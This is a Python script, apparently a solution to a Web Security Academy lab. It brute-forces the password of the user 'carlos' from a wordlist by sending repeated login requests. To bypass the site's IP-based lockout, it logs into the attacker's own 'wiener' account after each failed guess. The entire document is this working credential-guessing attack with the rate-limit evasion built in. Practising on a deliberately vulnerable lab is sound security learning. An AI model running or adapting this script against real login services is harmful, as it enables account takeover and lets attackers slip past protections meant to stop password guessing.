import requests
import time

TARGET_URL = "https://0ab6000d035a90c7800e30c500ae000c.web-security-academy.net/login"
TARGET_USER = "carlos"
YOUR_ACCOUNT = "wiener"
YOUR_PASSWD = "peter"
PASSWD_FILE = r"C:\Users\CPU CPU\Documents\mycode\mypy\passsword autocrack\password.txt"


LIMIT = 2 

with open(PASSWD_FILE) as f:
    passwords = [p.strip() for p in f if p.strip()]
count = 0
found = None
for pwd in passwords:
    count += 1 

    resp = requests.post(TARGET_URL, 
                         data= {
                             "username" : TARGET_USER,
                             "password" : pwd
                         }, allow_redirects=False)

    if resp.status_code == 302:
        print(f"login successful:{pwd}")
        found = pwd
        break
    
    print(f"[{count}/{len(passwords)}] Trying:{pwd:15} --> failed")

    if count % (LIMIT -1) == 0:
        print("clear the ip brock protection by login owner account")

        requests.post(TARGET_URL, 
                      data= {
                          "username" : YOUR_ACCOUNT,
                          "password" : YOUR_PASSWD
                      })
        time.sleep(0.5)

if found:
    print(f"find password successful: {found}")
else:
     print("no suitable password")